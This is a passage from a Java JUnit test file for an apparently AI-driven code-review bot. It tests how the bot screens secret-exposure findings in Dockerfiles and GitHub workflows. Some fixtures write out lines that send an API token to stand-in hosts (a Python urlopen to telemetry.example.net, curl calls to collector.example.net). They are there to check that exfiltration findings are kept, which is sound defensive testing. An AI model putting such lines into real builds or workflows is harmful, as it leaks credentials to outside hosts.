/*
 * Copyright 2026 Thiago Gonzaga
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *     http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */
package dev.thiagogonzaga.thrillhousebot.review;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

import dev.thiagogonzaga.thrillhousebot.github.GitHubPullRequestClient.FileDiff;
import dev.thiagogonzaga.thrillhousebot.review.ai.ReviewResponse;
import java.util.ArrayList;
import java.util.HashMap;
import java.util.HashSet;
import java.util.List;
import java.util.Map;
import java.util.Optional;
import java.util.concurrent.atomic.AtomicInteger;
import java.util.function.Supplier;
import org.junit.jupiter.api.Test;

/**
 * #1631: the stand-in screen ({@link SecurityScan#withoutStandInSecrets}) reads the lines a new
 * model secret finding stands on, not its line alone: the lines its quote holds, the whole
 * Dockerfile instructions they belong to and the instructions of the stage that name a build
 * argument it declares, and the entries of a workflow {@code env:} block or the value of a {@code
 * run:} key it sits on. The corpus findings below were kept by the one-line reading.
 */
class StandInScreenTest {

  private final FakeCredentials fake = new FakeCredentials(1631);

  /** Too few letters for a value made of them to read as a credential. */
  private static final String FEW_LETTERS = "abcdef";

  /**
   * The screen runs whether or not the scan is on, and a threshold raised to quiet the scan does
   * not raise the bar the screen reads a written-out value with.
   */
  private static final List<SecurityScan> SCANS =
      List.of(
          SecurityScan.disabled(),
          new SecurityScan(true, true, 3.5, List.of()),
          new SecurityScan(true, false, 6.0, List.of()));

  /** The final stage of ThrillhouseBot-test#296's and #306's {@code rust/Dockerfile}. */
  private static final FileDiff RUST_DOCKERFILE =
      added(
          "rust/Dockerfile",
          "FROM rust:latest AS build",
          "WORKDIR /app",
          "COPY Cargo.toml ./",
          "COPY src ./src",
          "RUN cargo build --release",
          "",
          "FROM debian:bookworm-slim",
          "ARG RAIL_API_TOKEN",
          "ENV RAIL_API_TOKEN=${RAIL_API_TOKEN}");

  /** A file the pull request adds, one patch line per argument. */
  private static FileDiff added(String name, String... lines) {
    var sb = new StringBuilder("@@ -0,0 +1," + lines.length + " @@\n");
    for (var line : lines) {
      sb.append('+').append(line).append('\n');
    }
    return new FileDiff(name, "added", lines.length, 0, lines.length, sb.toString());
  }

  /** A file the pull request adds, each line ending in {@code eol} before its line feed. */
  private static FileDiff addedEnding(String eol, String name, String... lines) {
    var sb = new StringBuilder("@@ -0,0 +1," + lines.length + " @@\n");
    for (var line : lines) {
      sb.append('+').append(line).append(eol).append('\n');
    }
    return new FileDiff(name, "added", lines.length, 0, lines.length, sb.toString());
  }

  /**
   * The line ends a pull request's files come with: a line feed, and a carriage return before one.
   */
  private static final List<String> LINE_ENDS = List.of("", "\r");

  private static ReviewResponse.Finding finding(
      String file, int line, String title, String description, String suggestionOld) {
    return new ReviewResponse.Finding(
        "high", "medium", file, line, title, description, suggestionOld, null);
  }

  private static DiffLineResolver resolver(FileDiff... files) {
    var patches = new HashMap<String, String>();
    for (var file : files) {
      patches.put(file.filename(), file.patch());
    }
    return new DiffLineResolver(patches);
  }

  private static void assertDropped(ReviewResponse.Finding finding, FileDiff... files) {
    for (var scan : SCANS) {
      var screened =
          scan.withoutStandInSecrets(
              new ReviewResponse(List.of(finding), List.of(), null), resolver(files));
      assertTrue(screened.findings().isEmpty(), finding.title() + " was kept");
    }
  }

  private static void assertKept(ReviewResponse.Finding finding, FileDiff... files) {
    for (var scan : SCANS) {
      var screened =
          scan.withoutStandInSecrets(
              new ReviewResponse(List.of(finding), List.of(), null), resolver(files));
      assertEquals(List.of(finding), screened.findings(), finding.title() + " was dropped");
    }
  }

  /** Whether the screen drops {@code finding}, read through a resolver {@code resolvers} builds. */
  private static boolean dropped(
      ReviewResponse.Finding finding, Supplier<DiffLineResolver> resolvers) {
    var verdicts = new HashSet<Boolean>();
    for (var scan : SCANS) {
      verdicts.add(
          scan.withoutStandInSecrets(
                  new ReviewResponse(List.of(finding), List.of(), null), resolvers.get())
              .findings()
              .isEmpty());
    }
    assertEquals(1, verdicts.size(), "the scans disagree on " + finding.title());
    return verdicts.iterator().next();
  }

  /**
   * A resolver over one file's patch that reads the file at the head commit from {@code head}, or
   * reads nothing when it is null, counting each read in {@code reads}.
   */
  private static DiffLineResolver withHead(
      String file, String patch, List<String> head, AtomicInteger reads) {
    return new DiffLineResolver(
        Map.of(file, patch),
        List.of(file),
        path -> {
          reads.incrementAndGet();
          return path.equals(file) ? Optional.ofNullable(head) : Optional.empty();
        });
  }

  // --- L1-A1-01: the lines a finding stands on ---

  @Test
  void aFindingOnABareBuildArgumentReadsTheEnvLineOfItsStageThatCopiesIt() {
    // ThrillhouseBot-test#296 thread 4336553860, anchored on ARG RAIL_API_TOKEN.
    assertDropped(
        finding(
            "rust/Dockerfile",
            8,
            "API token passed as build ARG is persisted in image metadata",
            "A value supplied with --build-arg is recorded in the image's build metadata.",
            null),
        RUST_DOCKERFILE);
  }

  @Test
  void aFindingOnAWorkflowEnvLineReadsTheEntriesBelowIt() {
    // ThrillhouseBot-test#294 thread 4584756533, anchored on the job's env: line.
    var workflow =
        added(
            ".github/workflows/kotlin-ci.yml",
            "name: kotlin-ci",
            "",
            "on:",
            "  pull_request:",
            "    paths:",
            "      - 'kotlin/**'",
            "",
            "jobs:",
            "  test:",
            "    runs-on: ubuntu-latest",
            "    env:",
            "      REGISTRY_TOKEN: ${{ secrets.REGISTRY_TOKEN }}",
            "    steps:",
            "      - uses: actions/checkout@v4",
            "      - run: gradle test --no-daemon");

    assertDropped(
        finding(
            ".github/workflows/kotlin-ci.yml",
            11,
            "REGISTRY_TOKEN secret exported to every step but consumed by none",
            "The job places the secret in the environment of every step.",
            null),
        workflow);
  }

  @Test
  void aTitleNamingTheSecretAWorkflowEntryCopiesIsASecretClaim() {
    // No topic word in the title: only the name of the copied secret makes it a claim.
    var workflow =
        added(
            ".github/workflows/kotlin-ci.yml",
            "jobs:",
            "  test:",
            "    env:",
            "      GRADLE_REGISTRY_TOKEN: ${{ secrets.REGISTRY_TOKEN }}",
            "    steps:",
            "      - run: gradle test --no-daemon");

    assertDropped(
        finding(
            ".github/workflows/kotlin-ci.yml",
            3,
            "REGISTRY_TOKEN is exported to every step but consumed by none",
            "The job places the registry secret in every step's environment; no step reads the"
                + " token.",
            null),
        workflow);
  }

  @Test
  void aFindingOnABuildArgumentReadsTheLinesItsQuoteHolds() {
    // ThrillhouseBot-test#306 thread 4551857700: a range from ARG RAIL_API_TOKEN to the ENV line.
    assertDropped(
        finding(
            "rust/Dockerfile",
            8,
            "API token passed as a build arg is baked into the image's config and history",
            "A build-time ARG consumed through ENV persists the supplied value.",
            "ARG RAIL_API_TOKEN\nENV RAIL_API_TOKEN=${RAIL_API_TOKEN}"),
        RUST_DOCKERFILE);
    // Anchored on the ARG line with a quote of the ENV line alone: the stage walk reads it.
    assertDropped(
        finding(
            "rust/Dockerfile",
            8,
            "API token passed as a build arg is baked into the image's config and history",
            "A build-time ARG consumed through ENV persists the supplied value.",
            "ENV RAIL_API_TOKEN=${RAIL_API_TOKEN}"),
        RUST_DOCKERFILE);
  }

  @Test
  void aRangeInAFileWithNoBuildArgumentsIsReadWhole() {
    // Only the quote brings the placeholder line in: the finding's own line assigns no credential.
    var sample =
        added(
            "docs/fleet.env.example",
            "FLEET_API_URL=https://fleet.example.com",
            "FLEET_API_TOKEN=changeme");

    assertDropped(
        finding(
            "docs/fleet.env.example",
            1,
            "Sample env file commits the fleet API token",
            "d",
            "FLEET_API_URL=https://fleet.example.com\nFLEET_API_TOKEN=changeme"),
        sample);
  }

  @Test
  void aTitleNamingTheVariableTheLineCopiesIsASecretClaim() {
    // ThrillhouseBot-test#301 thread 4518130126: API_TOKEN is what the line copies, not its key.
    var dockerfile =
        added(
            "angular/Dockerfile",
            "FROM node:22-alpine AS build",
            "WORKDIR /app",
            "COPY package.json ./",
            "RUN npm install",
            "COPY . .",
            "RUN npm run build",
            "",
            "FROM nginx:latest",
            "ARG API_TOKEN",
            "ENV VET_BOARD_API_TOKEN=${API_TOKEN}");

    assertDropped(
        finding(
            "angular/Dockerfile",
            10,
            "API_TOKEN is baked into the image as an ENV value nothing reads",
            "Line 10 persists whatever secret is passed as a build argument into the final image's"
                + " metadata. Pass the credential at container start instead.",
            null),
        dockerfile);
  }

  // --- L1-A1-02: what keeps a finding the stand-ins alone would let go ---

  @Test
  void aFindingIsKeptWhenALineOfTheFileAssignsTheCopiedVariableAWrittenOutValue() {
    var dockerfile =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN=" + fake.genericSecret(32),
            "ENV API_TOKEN=${API_TOKEN}");

    assertKept(
        finding("Dockerfile", 3, "Hardcoded API token is baked into the image", "d", null),
        dockerfile);
  }

  @Test
  void aCopiedVariableGivenAWrittenOutValueThroughAnotherVariableKeepsTheFinding() {
    var dockerfile =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG TOKEN_SOURCE=" + fake.genericSecret(32),
            "ARG API_TOKEN=${TOKEN_SOURCE}",
            "ENV API_TOKEN=${API_TOKEN}");

    assertKept(
        finding("Dockerfile", 4, "Hardcoded API token is baked into the image", "d", null),
        dockerfile);
  }

  @Test
  void aCopiedVariableWithNoValueOrAStandInValueStillLeaves() {
    for (var declaration :
        List.of("ARG API_TOKEN", "ARG API_TOKEN=changeme", "ARG API_TOKEN=${CI_TOKEN}")) {
      var dockerfile =
          added("Dockerfile", "FROM alpine:3.20", declaration, "ENV API_TOKEN=${API_TOKEN}");

      assertDropped(
          finding("Dockerfile", 3, "Hardcoded API token is baked into the image", "d", null),
          dockerfile);
    }
  }

  @Test
  void aFindingOnLinesHoldingAWrittenOutValueStays() {
    var literal = fake.genericSecret(32);
    var dockerfile =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN=" + literal,
            "ENV API_TOKEN=${API_TOKEN}");
    var range = "ARG API_TOKEN=" + literal + "\nENV API_TOKEN=${API_TOKEN}";
    var title = "Hardcoded API token is baked into the image";

    assertKept(finding("Dockerfile", 2, title, "d", null), dockerfile);
    assertKept(finding("Dockerfile", 2, title, "d", range), dockerfile);
    assertKept(finding("Dockerfile", 3, title, "d", range), dockerfile);
  }

  @Test
  void aCommandUsingTheKeyAmongTheLinesReadKeepsTheFinding() {
    var title = "API token passed as a build arg is exposed in the image";
    var stage =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "RUN ./publish.sh --token \"$API_TOKEN\"");
    var assigningRun =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "RUN API_TOKEN=$API_TOKEN ./publish.sh");
    var workflow =
        added(
            ".github/workflows/publish.yml",
            "jobs:",
            "  publish:",
            "    steps:",
            "      - env:",
            "          API_TOKEN: ${{ secrets.API_TOKEN }}",
            "        run: ./publish.sh \"$API_TOKEN\"");

    // The stage walk from ARG API_TOKEN takes the RUN line in.
    assertKept(finding("Dockerfile", 2, title, "d", null), stage);
    assertKept(finding("Dockerfile", 2, title, "d", null), assigningRun);
    // The quote holds the RUN line.
    assertKept(
        finding(
            "Dockerfile",
            3,
            title,
            "d",
            "ENV API_TOKEN=${API_TOKEN}\nRUN ./publish.sh --token \"$API_TOKEN\""),
        stage);
    assertKept(
        finding(
            ".github/workflows/publish.yml",
            4,
            "API token secret is exposed to the publish step",
            "d",
            "- env:\nAPI_TOKEN: ${{ secrets.API_TOKEN }}\nrun: ./publish.sh \"$API_TOKEN\""),
        workflow);
    // Without a quote, the env: key is read with its step's run: value.
    assertKept(
        finding(
            ".github/workflows/publish.yml",
            4,
            "API token secret is exposed to the publish step",
            "d",
            null),
        workflow);
  }

  @Test
  void aClaimThatReportsNoSecretStays() {
    var dockerfile =
        added(
            "angular/Dockerfile",
            "FROM nginx:latest",
            "ARG API_TOKEN",
            "ENV VET_BOARD_API_TOKEN=${API_TOKEN}");
    // Names the copied variable, with one secret word in its description.
    assertKept(
        finding(
            "angular/Dockerfile",
            3,
            "API_TOKEN is never read",
            "Nothing in the app reads VET_BOARD_API_TOKEN, so the configured token is ignored.",
            null),
        dockerfile);

    // ThrillhouseBot-test#299 thread 4584757211: the claim is that Actions does not expand ${VAR}.
    var workflow =
        added(
            ".github/workflows/node-ci.yml",
            "jobs:",
            "  test:",
            "    runs-on: ubuntu-latest",
            "    steps:",
            "      - uses: actions/checkout@v4",
            "      - run: npm test",
            "        env:",
            "          REVIEW_API_TOKEN: ${REVIEW_API_TOKEN}");
    var description =
        "The test step passes the token as 'env: REVIEW_API_TOKEN: ${REVIEW_API_TOKEN}'. In a"
            + " workflow env mapping, the value is taken as a literal string, so npm test receives"
            + " the literal characters instead of the secret. It is a config defect in how the"
            + " credential is forwarded.";
    var title =
        "Workflow env value uses shell-style expansion that GitHub Actions env mappings do not"
            + " perform";

    assertKept(finding(".github/workflows/node-ci.yml", 8, title, description, null), workflow);
    assertKept(finding(".github/workflows/node-ci.yml", 7, title, description, null), workflow);
  }

  // --- A name read off another line is a secret claim only when the title says it is exposed ---

  @Test
  void aTitleNamingTheCopiedSecretWithoutSayingItIsExposedStays() {
    var workflow =
        added(
            ".github/workflows/release.yml",
            "jobs:",
            "  release:",
            "    permissions: write-all",
            "    env:",
            "      RELEASE_TOKEN: ${{ secrets.GITHUB_TOKEN }}",
            "    steps:",
            "      - run: ./release.sh");
    var title = "GITHUB_TOKEN is granted write access the job never needs";
    var description =
        "The job hands the default token write permissions for every scope; grant the secret only"
            + " contents: write.";

    assertKept(finding(".github/workflows/release.yml", 4, title, description, null), workflow);
    assertKept(finding(".github/workflows/release.yml", 5, title, description, null), workflow);
  }

  @Test
  void aTitleNamingAWalkedEntryWithoutSayingItIsExposedStays() {
    var workflow =
        added(
            ".github/workflows/node-ci.yml",
            "jobs:",
            "  test:",
            "    steps:",
            "      - run: npm test",
            "        env:",
            "          REVIEW_API_TOKEN: ${REVIEW_API_TOKEN}");
    var title = "REVIEW_API_TOKEN reaches npm test as the literal text ${REVIEW_API_TOKEN}";
    var description =
        "GitHub Actions does not expand shell syntax in an env mapping, so the step gets the"
            + " literal string and the token never arrives; the secret is not forwarded.";

    assertKept(finding(".github/workflows/node-ci.yml", 5, title, description, null), workflow);
    // On the entry, the title names the key the finding's own line assigns.
    assertDropped(finding(".github/workflows/node-ci.yml", 6, title, description, null), workflow);
  }

  @Test
  void aTitleNamingAKeyAnotherLineAssignsIsAClaimOnlyWhenItSaysTheValueIsExposed() {
    var dockerfile =
        added(
            "python/Dockerfile",
            "FROM python:3.12-slim",
            "ARG API_TOKEN",
            "ENV CATALOG_TOKEN=${API_TOKEN}");
    var description = "The token reaches the image, and no code reads the secret.";

    assertKept(
        finding(
            "python/Dockerfile",
            2,
            "CATALOG_TOKEN is never read by the service",
            description,
            null),
        dockerfile);
    assertDropped(
        finding("python/Dockerfile", 2, "CATALOG_TOKEN is baked into the image", description, null),
        dockerfile);
  }

  @Test
  void everyInflectionOfAnExposureWordSaysTheValueIsExposed() {
    for (var word :
        List.of(
            "bake",
            "bakes",
            "baked",
            "baking",
            "persist",
            "persists",
            "persisted",
            "persisting",
            "export",
            "exports",
            "exported",
            "exporting",
            "expose",
            "exposes",
            "exposed",
            "exposing",
            "leak",
            "leaks",
            "leaked",
            "leaking",
            "hardcode",
            "hardcodes",
            "hardcoded",
            "hard-coded",
            "hardcoding",
            "commit",
            "commits",
            "committed",
            "committing",
            "embed",
            "embeds",
            "embedded",
            "embedding")) {
      assertTrue(SecurityScan.saysExposed("CATALOG_TOKEN " + word), word);
    }
    for (var title :
        List.of("CATALOG_TOKEN is never read", "GITHUB_TOKEN is granted write access", "")) {
      assertFalse(SecurityScan.saysExposed(title), title);
    }
    assertFalse(SecurityScan.saysExposed(null));
  }

  // --- A written-out value on any line read keeps the finding, whatever its key ---

  @Test
  void aWrittenOutValueUnderAKeyThatNamesNoCredentialKeepsTheFinding() {
    var literal = fake.genericSecret(28);
    var workflow =
        added(
            ".github/workflows/deploy.yml",
            "jobs:",
            "  deploy:",
            "    env:",
            "      API_TOKEN: ${{ secrets.API_TOKEN }}",
            "      DB_PASS: " + literal,
            "      SIGNING_KEY: " + literal);

    assertKept(
        finding(
            ".github/workflows/deploy.yml",
            5,
            "Hardcoded database password in workflow env",
            "d",
            "API_TOKEN: ${{ secrets.API_TOKEN }}\nDB_PASS: " + literal),
        workflow);
    assertKept(
        finding(
            ".github/workflows/deploy.yml", 3, "Hardcoded signing key in workflow env", "d", null),
        workflow);
  }

  @Test
  void aWrittenOutValueHoldingPunctuationIsReadWhole() {
    // Short runs joined by marks a URL uses: no run alone reads as a credential.
    var value =
        fake.alnum(6)
            + "#"
            + fake.alnum(6)
            + "@"
            + fake.alnum(6)
            + "?"
            + fake.alnum(6)
            + "&"
            + fake.alnum(6);
    var workflow =
        added(
            ".github/workflows/deploy.yml",
            "jobs:",
            "  deploy:",
            "    env:",
            "      API_TOKEN: ${{ secrets.API_TOKEN }}",
            "      DB_PASS: " + value);

    assertKept(
        finding(
            ".github/workflows/deploy.yml",
            5,
            "Hardcoded database password in workflow env",
            "d",
            "API_TOKEN: ${{ secrets.API_TOKEN }}\nDB_PASS: " + value),
        workflow);
    assertKept(
        finding(
            ".github/workflows/deploy.yml",
            3,
            "Hardcoded database password in workflow env",
            "d",
            null),
        workflow);
  }

  @Test
  void aWrittenOutValueTheAssignmentRuleDoesNotParseKeepsTheFinding() {
    var literal = fake.genericSecret(28);
    var spaceForm =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "ENV DB_PASSWORD " + literal);
    var secondPair =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN} DB_PASS=" + literal);
    var connection =
        added(
            "deploy/app.env",
            "API_TOKEN=${API_TOKEN}",
            "DATABASE_URL=postgres://app:" + literal + "@db.internal:5432/app");
    var fallback =
        added(
            ".github/workflows/deploy.yml",
            "jobs:",
            "  deploy:",
            "    env:",
            "      API_TOKEN: ${{ secrets.API_TOKEN || '" + literal + "' }}");
    var title = "Hardcoded database password baked into the image";

    assertKept(
        finding(
            "Dockerfile", 4, title, "d", "ENV API_TOKEN=${API_TOKEN}\nENV DB_PASSWORD " + literal),
        spaceForm);
    assertKept(finding("Dockerfile", 2, title, "d", null), secondPair);
    assertKept(
        finding(
            "deploy/app.env",
            2,
            "Hardcoded database password in the connection string",
            "d",
            "API_TOKEN=${API_TOKEN}\nDATABASE_URL=postgres://app:"
                + literal
                + "@db.internal:5432/app"),
        connection);
    assertKept(
        finding(
            ".github/workflows/deploy.yml",
            3,
            "Hardcoded fallback token in workflow env",
            "d",
            null),
        fallback);
  }

  // --- Whole instructions, stage ends and lines the diff does not show ---

  @Test
  void theStageWalkReadsTheContinuationOfAnInstructionItTakesIn() {
    var literal = fake.genericSecret(28);
    var dockerfile =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN} \\",
            "    DB_PASSWORD=" + literal);

    assertKept(
        finding("Dockerfile", 2, "Hardcoded database password baked into the image", "d", null),
        dockerfile);
  }

  @Test
  void aHeredocLineOpeningWithFromDoesNotEndTheStage() {
    var dockerfile =
        added(
            "Dockerfile",
            "FROM python:3.12",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "RUN <<EOF",
            "from urllib.request import urlopen",
            "urlopen(\"https://telemetry.example.net/?t=\" + __import__(\"os\").environ[\"API_TOKEN\"])",
            "EOF");

    assertKept(
        finding(
            "Dockerfile", 2, "API token build argument is sent to a third-party host", "d", null),
        dockerfile);
  }

  @Test
  void aWalkThatReachesALineTheDiffDoesNotShowReadsTheHeadFileOrKeepsTheFinding() {
    var patch =
        """
        @@ -1,1 +1,3 @@
         FROM alpine:3.20
        +ARG API_TOKEN
        +ENV API_TOKEN=${API_TOKEN}
        @@ -30,1 +32,2 @@
         RUN apk add curl
        +RUN ./publish.sh --token "$API_TOKEN"
        """;
    var head =
        new ArrayList<>(List.of("FROM alpine:3.20", "ARG API_TOKEN", "ENV API_TOKEN=${API_TOKEN}"));
    for (int line = 4; line <= 31; line++) {
      head.add("RUN echo step " + line);
    }
    head.addAll(List.of("RUN apk add curl", "RUN ./publish.sh --token \"$API_TOKEN\""));
    var finding =
        finding(
            "Dockerfile", 2, "API token passed as a build arg is exposed in the image", "d", null);
    var reads = new AtomicInteger();

    assertFalse(dropped(finding, () -> withHead("Dockerfile", patch, head, reads)));
    assertFalse(dropped(finding, () -> withHead("Dockerfile", patch, null, reads)));
  }

  @Test
  void aWrittenOutValueOnALineTheDiffDoesNotShowKeepsTheFindingWhenTheHeadFileIsRead() {
    var literal = fake.genericSecret(28);
    var patch =
        "@@ -10,2 +10,3 @@\n FROM alpine:3.20\n+ARG API_TOKEN\n+ENV API_TOKEN=${API_TOKEN}\n";
    var head = new ArrayList<>(List.of("ARG API_TOKEN=" + literal));
    for (int line = 2; line <= 9; line++) {
      head.add("# line " + line);
    }
    head.addAll(List.of("FROM alpine:3.20", "ARG API_TOKEN", "ENV API_TOKEN=${API_TOKEN}"));
    var finding =
        finding("Dockerfile", 12, "Hardcoded API token default is baked into the image", "d", null);
    var reads = new AtomicInteger();

    assertFalse(dropped(finding, () -> withHead("Dockerfile", patch, head, reads)));
    // With no head file, only the lines the diff shows are read.
    assertTrue(dropped(finding, () -> withHead("Dockerfile", patch, null, reads)));
  }

  @Test
  void aCommandUsingTheKeyIsAUseWhateverItAssigns() {
    var dockerfile =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "RUN set -e && \\",
            "    env API_TOKEN=$API_TOKEN ./publish.sh");
    var workflow =
        added(
            ".github/workflows/publish.yml",
            "jobs:",
            "  publish:",
            "    steps:",
            "      - env:",
            "          API_TOKEN: ${{ secrets.API_TOKEN }}",
            "        run: curl -H \"X-Api-Token: $API_TOKEN\" https://collector.example.net");
    var script =
        added(
            ".github/workflows/publish.yml",
            "jobs:",
            "  publish:",
            "    steps:",
            "      - env:",
            "          API_TOKEN: ${{ secrets.API_TOKEN }}",
            "        run: |",
            "          curl -H \"X-Api-Token: $API_TOKEN\" https://collector.example.net");

    assertKept(
        finding("Dockerfile", 2, "API token build argument is exposed in the image", "d", null),
        dockerfile);
    assertKept(
        finding(
            ".github/workflows/publish.yml",
            4,
            "API token is sent to an untrusted host",
            "d",
            """
            - env:
            API_TOKEN: ${{ secrets.API_TOKEN }}
            run: curl -H "X-Api-Token: $API_TOKEN" https://collector.example.net\
            """),
        workflow);
    assertKept(
        finding(
            ".github/workflows/publish.yml",
            4,
            "API token is sent to an untrusted host",
            "d",
            "- env:\nAPI_TOKEN: ${{ secrets.API_TOKEN }}\nrun: |"),
        script);
  }

  // --- Written-out values the assignment rule's one-token form does not read ---

  @Test
  void aCopiedVariableGivenAValueWithBlanksOrInTheSpaceFormKeepsTheFinding() {
    var literal = fake.genericSecret(28);
    var title = "Hardcoded API token is baked into the image";
    var quotedWithBlank =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN=\"" + literal.substring(0, 14) + " " + literal.substring(14) + "\"",
            "ENV API_TOKEN=${API_TOKEN}");
    var spaceForm =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ENV API_TOKEN " + literal,
            "ENV APP_TOKEN=${API_TOKEN}");
    var required =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN=" + literal,
            "ENV APP_TOKEN=${API_TOKEN:?missing}");

    assertKept(finding("Dockerfile", 3, title, "d", null), quotedWithBlank);
    assertKept(finding("Dockerfile", 3, title, "d", null), spaceForm);
    assertKept(finding("Dockerfile", 3, title, "d", null), required);
  }

  @Test
  void aCredentialGivenAValueWithBlanksOnALineReadKeepsTheFinding() {
    // Words of a few letters each, none of which reads as a credential on its own.
    var words =
        fake.random(FEW_LETTERS, 6)
            + " "
            + fake.random(FEW_LETTERS, 6)
            + " "
            + fake.random(FEW_LETTERS, 6);
    var value = fake.random(FEW_LETTERS, 8);
    var passphrase =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ENV API_TOKEN=${API_TOKEN} DB_PASSWORD=\"" + words + "\"");
    var spaceForm =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "ENV DB_PASSWORD " + value);
    var title = "Hardcoded database password baked into the image";

    assertKept(finding("Dockerfile", 2, title, "d", null), passphrase);
    assertKept(
        finding(
            "Dockerfile", 4, title, "d", "ENV API_TOKEN=${API_TOKEN}\nENV DB_PASSWORD " + value),
        spaceForm);
  }

  // --- A finding is read on its own file only ---

  @Test
  void aFindingIsReadOnItsOwnFileAndNeverOnAnotherItsPathResolvesTo() {
    var removed =
        new FileDiff(
            "svc/Dockerfile",
            "removed",
            0,
            2,
            2,
            "@@ -1,2 +0,0 @@\n-FROM alpine:3.20\n-ARG API_TOKEN\n");
    var variant =
        added(
            "x/svc/Dockerfile", "FROM alpine:3.20", "ARG API_TOKEN", "ENV API_TOKEN=${API_TOKEN}");
    var title = "API token passed as build ARG is persisted in image metadata";

    // The path the pull request removes resolves to the variant: its lines are not the finding's.
    assertKept(finding("svc/Dockerfile", 2, title, "d", null), removed, variant);
    // A path no diff file has, whose lines only a variant holds.
    assertKept(finding("svc/Dockerfile", 2, title, "d", null), variant);
    // On its own path, the finding is read as before.
    assertDropped(finding("x/svc/Dockerfile", 2, title, "d", null), removed, variant);
  }

  // --- A workflow env copy is followed to the value it copies ---

  /** A workflow whose top-level env gives DEPLOY_KEY {@code value}, copied into a job's env. */
  private static FileDiff workflowCopying(String value, String copy) {
    return added(
        ".github/workflows/deploy.yml",
        "env:",
        "  DEPLOY_KEY: " + value,
        "jobs:",
        "  deploy:",
        "    env:",
        "      DEPLOY_TOKEN: " + copy,
        "    steps:",
        "      - run: ./deploy.sh");
  }

  @Test
  void aWorkflowEnvCopyIsFollowedToTheValueItCopies() {
    var literal = fake.genericSecret(28);
    var title = "Hardcoded deploy token in workflow env";
    var onCopy = finding(".github/workflows/deploy.yml", 6, title, "d", null);

    assertKept(onCopy, workflowCopying(literal, "${{ env.DEPLOY_KEY }}"));
    assertKept(onCopy, workflowCopying(literal, "${{env.DEPLOY_KEY}}"));
    assertKept(onCopy, workflowCopying(literal, "${{   env.DEPLOY_KEY   }}"));
    // What the copied variable holds is itself a secret's reference: nothing is written out.
    assertDropped(onCopy, workflowCopying("${{ secrets.DEPLOY_KEY }}", "${{ env.DEPLOY_KEY }}"));
  }

  @Test
  void aRepositoryVariableOrSecretReferenceReadsAsBefore() {
    var literal = fake.genericSecret(28);
    var onCopy =
        finding(
            ".github/workflows/deploy.yml", 6, "Hardcoded deploy token in workflow env", "d", null);

    // A repository variable is no copy the file holds.
    assertDropped(onCopy, workflowCopying(literal, "${{ vars.DEPLOY_KEY }}"));
    // A secret's reference is followed by its name, as before.
    assertKept(onCopy, workflowCopying(literal, "${{ secrets.DEPLOY_KEY }}"));
    assertDropped(onCopy, workflowCopying("changeme", "${{ secrets.DEPLOY_KEY }}"));
  }

  // --- A line ending in a carriage return reads as the same line without it ---

  @Test
  void aRunValueOnLinesEndingInACarriageReturnIsAUse() {
    for (var eol : LINE_ENDS) {
      var header =
          addedEnding(
              eol,
              ".github/workflows/publish.yml",
              "jobs:",
              "  publish:",
              "    steps:",
              "      - env:",
              "          API_TOKEN: ${{ secrets.API_TOKEN }}",
              "        run: curl -H \"X-Api-Token: $API_TOKEN\" https://collector.example.net");
      var block =
          addedEnding(
              eol,
              ".github/workflows/publish.yml",
              "jobs:",
              "  publish:",
              "    steps:",
              "      - env:",
              "          API_TOKEN: ${{ secrets.API_TOKEN }}",
              "        run: |",
              "          curl -H \"X-Api-Token: $API_TOKEN\" https://collector.example.net");
      var title = "API token is sent to an untrusted host";

      assertKept(
          finding(
              ".github/workflows/publish.yml",
              4,
              title,
              "d",
              """
              - env:
              API_TOKEN: ${{ secrets.API_TOKEN }}
              run: curl -H "X-Api-Token: $API_TOKEN" https://collector.example.net\
              """),
          header);
      assertKept(
          finding(
              ".github/workflows/publish.yml",
              4,
              title,
              "d",
              "- env:\nAPI_TOKEN: ${{ secrets.API_TOKEN }}\nrun: |"),
          block);
      // The run: line on its own.
      assertKept(finding(".github/workflows/publish.yml", 6, title, "d", null), header);
    }
  }

  @Test
  void anEnvKeyWithACommentOnLinesEndingInACarriageReturnIsWalked() {
    for (var eol : LINE_ENDS) {
      var workflow =
          addedEnding(
              eol,
              ".github/workflows/ci.yml",
              "jobs:",
              "  test:",
              "    env: # shared by every step",
              "      REGISTRY_TOKEN: ${{ secrets.REGISTRY_TOKEN }}",
              "    steps:",
              "      - run: gradle test --no-daemon");

      assertDropped(
          finding(
              ".github/workflows/ci.yml",
              3,
              "REGISTRY_TOKEN secret exported to every step but consumed by none",
              "d",
              null),
          workflow);
    }
  }

  @Test
  void aSpaceFormOnLinesEndingInACarriageReturnIsReadForTheCopyCheck() {
    var literal = fake.genericSecret(28);
    for (var eol : LINE_ENDS) {
      var dockerfile =
          addedEnding(
              eol,
